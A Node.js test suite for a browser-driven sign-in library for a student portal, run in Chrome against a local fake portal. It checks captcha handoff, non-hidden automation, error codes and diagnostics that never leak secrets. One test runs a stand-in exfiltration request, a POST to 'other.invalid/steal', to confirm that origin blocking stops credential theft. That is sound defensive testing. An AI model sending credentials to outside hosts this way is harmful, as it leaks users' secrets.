/**
 * The sign-in, driven in the installed Google Chrome against the local fake
 * portal. These tests skip when Chrome cannot be started.
 */
const { test, before, after, beforeEach } = require('node:test');
const assert = require('node:assert/strict');
const { createSession } = require('../src/session');
const { signIn } = require('../src/login');
const { launchBrowser, restrictToOrigin } = require('../src/browser');
const { startFakePortal, LOGIN } = require('./helpers/fakePortal');
const { chromeAvailable, FAST_TIMINGS } = require('./helpers/browser');
const { FAKE_NETID, FAKE_PASSWORD, FAKE_CAPTCHA } = require('./fixtures/loginPages');

let portal;
let haveChrome = false;
before(async () => { haveChrome = await chromeAvailable(); });
beforeEach(async () => { if (portal) await portal.close(); portal = null; });
after(async () => { if (portal) await portal.close(); });

const credentials = (overrides = {}) => ({ netid: FAKE_NETID, password: FAKE_PASSWORD, ...overrides });
const answerWith = (text, seen = []) => async (png) => { seen.push(png); return text; };
const open = async (options, portalOptions) => {
  portal = await startFakePortal(portalOptions);
  return createSession({ portalUrl: portal.baseUrl, headless: true, timings: FAST_TIMINGS, credentials: credentials(), captcha: answerWith(FAKE_CAPTCHA), ...options });
};
const skipWithoutChrome = (t) => { if (!haveChrome) { t.skip('Google Chrome is not available here'); return true; } return false; };

test('signs in: fills the visible fields, passes the captcha picture to the caller and lands on the home page', async (t) => {
  if (skipWithoutChrome(t)) return;
  const seen = [];
  const session = await open({ captcha: answerWith(FAKE_CAPTCHA, seen) });
  try {
    assert.match(session.page.url(), /\/students\/home\.jsp$/);
    assert.equal(portal.posts.length, 1);
    const post = portal.posts[0];
    assert.equal(post.netid, FAKE_NETID);
    assert.equal(post.passwordMatches, true);
    assert.equal(post.captcha, FAKE_CAPTCHA);
    assert.equal(post.decoyFilled, false, 'the hidden decoy input is never touched');
    assert.ok(post.names.some((n) => n.startsWith('dtoken_')), "the page's own script added its token, not this library");
    assert.equal(seen.length, 1);
    assert.deepEqual([...seen[0].subarray(0, 4)], [0x89, 0x50, 0x4e, 0x47], 'the caller gets a PNG');
  } finally {
    await session.close();
  }
});

test('does not hide that the browser is automated, or what it is', async (t) => {
  if (skipWithoutChrome(t)) return;
  const session = await open();
  await session.close();
  const post = portal.posts[0];
  assert.equal(post.telemetry.webdriver, true, 'navigator.webdriver is left as the browser reports it');
  assert.doesNotMatch(post.userAgent, /srmist-scraper/, 'a browser sign-in uses the browser\'s own identity');
});

test('a rejected sign-in is auth_failed, is not retried, and names no secret', async (t) => {
  if (skipWithoutChrome(t)) return;
  await assert.rejects(open({ captcha: answerWith('wrong1') }), (err) => {
    assert.equal(err.code, 'auth_failed');
    for (const secret of [FAKE_PASSWORD, FAKE_NETID, 'wrong1']) assert.ok(!err.message.includes(secret));
    return true;
  });
  assert.equal(portal.posts.length, 1);
});

test('diagnostics describe where a rejected post landed, with the page text, and never a secret', async (t) => {
  if (skipWithoutChrome(t)) return;
  const reports = [];
  await assert.rejects(open({ captcha: answerWith('wrong1'), onDiagnostics: (info) => reports.push(info) }), { code: 'auth_failed' });
  assert.equal(reports.length, 1);
  const [report] = reports;
  assert.equal(report.classified_as, 'rejected');
  assert.deepEqual(report.chain.map((c) => c.status), [200, 200], 'the sign-in page, then the page the post answered with');
  assert.equal(report.form_present, true);
  assert.equal(report.captcha_image_present, true);
  assert.match(report.page_text, /Invalid login/);
  assert.equal(typeof report.form_text, 'string');
  assert.deepEqual(report.dialogs, []);
  const text = JSON.stringify(report);
  for (const secret of [FAKE_PASSWORD, FAKE_NETID, 'wrong1']) assert.ok(!text.includes(secret), 'no secret in diagnostics');
});

test('a JavaScript alert is dismissed as before and its text reaches the diagnostics of a rejection only', async (t) => {
  if (skipWithoutChrome(t)) return;
  const reports = [];
  await assert.rejects(open({ captcha: answerWith('wrong1'), onDiagnostics: (info) => reports.push(info) }, { page: { alertText: 'Made-up alert text' } }), { code: 'auth_failed' });
  assert.deepEqual(reports[0].dialogs.slice(0, 1), ['Made-up alert text']);
  await portal.close();
  const good = [];
  const session = await open({ onDiagnostics: (info) => good.push(info) }, { page: { alertText: 'Made-up alert text' } });
  await session.close();
  assert.equal(good[0].dialogs, 1, 'a count only');
  assert.ok(!JSON.stringify(good[0]).includes('Made-up alert text'));
});

test('diagnostics for a sign-in that worked show the redirect chain but none of the page text', async (t) => {
  if (skipWithoutChrome(t)) return;
  const reports = [];
  const session = await open({ onDiagnostics: (info) => reports.push(info) });
  await session.close();
  assert.equal(reports[0].classified_as, 'signed_in');
  assert.deepEqual(reports[0].chain.map((c) => c.status), [200, 302, 200]);
  assert.equal(reports[0].page_text, null);
  assert.equal(reports[0].dialogs, 0, 'only a count of alerts, no text, when the form is gone');
  assert.ok(reports[0].chain.every((c) => !c.path.includes('?')));
});

test('a diagnostics callback that throws cannot change the result', async (t) => {
  if (skipWithoutChrome(t)) return;
  const session = await open({ onDiagnostics: () => { throw new Error('nope'); } });
  await session.close();
});

test('a wrong password is rejected the same way', async (t) => {
  if (skipWithoutChrome(t)) return;
  await assert.rejects(open({ credentials: credentials({ password: 'a-different-password' }) }), { code: 'auth_failed' });
});

test('a decoy captcha is refused before anything is typed or posted', async (t) => {
  if (skipWithoutChrome(t)) return;
  await assert.rejects(open({}, { page: { decoyCaptcha: true } }), { code: 'portal_challenge' });
  assert.equal(portal.posts.length, 0);
});

test('a captcha function that fails or answers nothing means nothing is submitted', async (t) => {
  if (skipWithoutChrome(t)) return;
  await assert.rejects(open({ captcha: async () => { throw new Error('secret detail'); } }), (err) => err.code === 'captcha_unanswered' && !err.message.includes('secret'));
  await portal.close();
  await assert.rejects(open({ captcha: async () => '   ' }), { code: 'captcha_unanswered' });
  assert.equal(portal.posts.length, 0);
});

test('an error page after the post is portal_changed, a 429 is rate_limited', async (t) => {
  if (skipWithoutChrome(t)) return;
  await assert.rejects(open({ captcha: answerWith('wrong1') }, { onFailure: 'error500' }), { code: 'portal_changed' });
  await portal.close();
  await assert.rejects(open({ captcha: answerWith('wrong1') }, { onFailure: 'limited' }), { code: 'rate_limited' });
});

test('bad input is refused before a browser starts', async () => {
  await assert.rejects(createSession({ credentials: { netid: 'toolongnetid', password: 'x' } }), { code: 'invalid_credentials' });
  await assert.rejects(createSession({ credentials: credentials(), headless: true }), TypeError);
  await assert.rejects(createSession({ credentials: credentials(), captcha: 'x', portalUrl: 'http://sp.example.test' }), TypeError);
});

test('an unreachable portal is portal_unreachable', async (t) => {
  if (skipWithoutChrome(t)) return;
  const gone = await startFakePortal();
  const url = gone.baseUrl;
  await gone.close();
  await assert.rejects(createSession({ credentials: credentials(), captcha: answerWith('x'), headless: true, portalUrl: url, timings: FAST_TIMINGS }), { code: 'portal_unreachable' });
});

test('browser mode: the student types the captcha and presses Login in the window', async (t) => {
  if (skipWithoutChrome(t)) return;
  portal = await startFakePortal();
  const browser = await launchBrowser({ headless: true });
  try {
    const context = await browser.newContext();
    const page = await context.newPage();
    const attempt = signIn(page, { credentials: credentials(), captcha: 'browser', loginUrl: `${portal.baseUrl}${LOGIN}`, timings: FAST_TIMINGS });
    // The "student": waits for the captcha field to have focus, then types and submits.
    await page.waitForFunction(() => document.activeElement && document.activeElement.name === 'captcha');
    await page.keyboard.type(FAKE_CAPTCHA);
    await page.keyboard.press('Enter');
    await attempt;
    assert.match(page.url(), /home\.jsp$/);
    assert.equal(portal.posts[0].telemetry.keys, FAKE_CAPTCHA.length + 1, 'the typing was real keyboard input by the "student"');
  } finally {
    await browser.close();
  }
});

test('manual entry: the program types nothing and the student fills all three fields', async (t) => {
  if (skipWithoutChrome(t)) return;
  portal = await startFakePortal();
  const browser = await launchBrowser({ headless: true });
  try {
    const page = await (await browser.newContext()).newPage();
    const attempt = signIn(page, { credentials: null, captcha: 'browser', manualEntry: true, loginUrl: `${portal.baseUrl}${LOGIN}`, timings: FAST_TIMINGS });
    await page.waitForFunction(() => document.activeElement && document.activeElement.name === 'username');
    assert.equal(await page.inputValue('input[name="username"]'), '', 'nothing was typed for the student');
    assert.equal(await page.inputValue('input[name="password"]'), '');
    await page.keyboard.type(FAKE_NETID);
    await page.keyboard.press('Tab');
    await page.keyboard.type(FAKE_PASSWORD);
    await page.focus('input[name="captcha"]');
    await page.keyboard.type(FAKE_CAPTCHA);
    await page.keyboard.press('Enter');
    await attempt;
    assert.match(page.url(), /home\.jsp$/);
    assert.equal(portal.posts[0].telemetry.keys, FAKE_NETID.length + FAKE_PASSWORD.length + FAKE_CAPTCHA.length + 2, 'every character was a real key press by the "student"');
  } finally {
    await browser.close();
  }
});

test('manual entry needs the window: a captcha function is refused before a browser starts', async () => {
  await assert.rejects(createSession({ manualEntry: true, captcha: async () => 'x', headless: true }), TypeError);
  await assert.rejects(createSession({ manualEntry: true, headless: true }), TypeError);
});

test('browser mode: nobody answering is captcha_unanswered, not a hang', async (t) => {
  if (skipWithoutChrome(t)) return;
  portal = await startFakePortal();
  const browser = await launchBrowser({ headless: true });
  try {
    const page = await (await browser.newContext()).newPage();
    await assert.rejects(signIn(page, { credentials: credentials(), captcha: 'browser', loginUrl: `${portal.baseUrl}${LOGIN}`, timings: { ...FAST_TIMINGS, studentMs: 500 } }), { code: 'captcha_unanswered' });
    assert.equal(portal.posts.length, 0);
  } finally {
    await browser.close();
  }
});

test('requests to any other origin are refused, so credentials cannot leave', async (t) => {
  if (skipWithoutChrome(t)) return;
  portal = await startFakePortal();
  const browser = await launchBrowser({ headless: true });
  try {
    const context = await browser.newContext();
    const state = await restrictToOrigin(context, portal.baseUrl);
    const page = await context.newPage();
    await page.goto(`${portal.baseUrl}${LOGIN}`);
    const outcome = await page.evaluate(() => fetch('http://other.invalid/steal', { method: 'POST', body: 'x' }).then(() => 'sent', () => 'refused'));
    assert.equal(outcome, 'refused');
    assert.deepEqual(state.blocked, ['http://other.invalid']);
  } finally {
    await browser.close();
  }
});

test('a missing Chrome is browser_unavailable', async () => {
  const missing = { launch: async () => { throw new Error("browserType.launch: Chromium distribution 'chrome' is not found at /x"); } };
  await assert.rejects(createSession({ credentials: credentials(), captcha: answerWith('x'), headless: true, browserType: missing }), { code: 'browser_unavailable' });
  const other = { launch: async () => { throw new Error('something else'); } };
  await assert.rejects(createSession({ credentials: credentials(), captcha: answerWith('x'), headless: true, browserType: other }), /something else/);
});
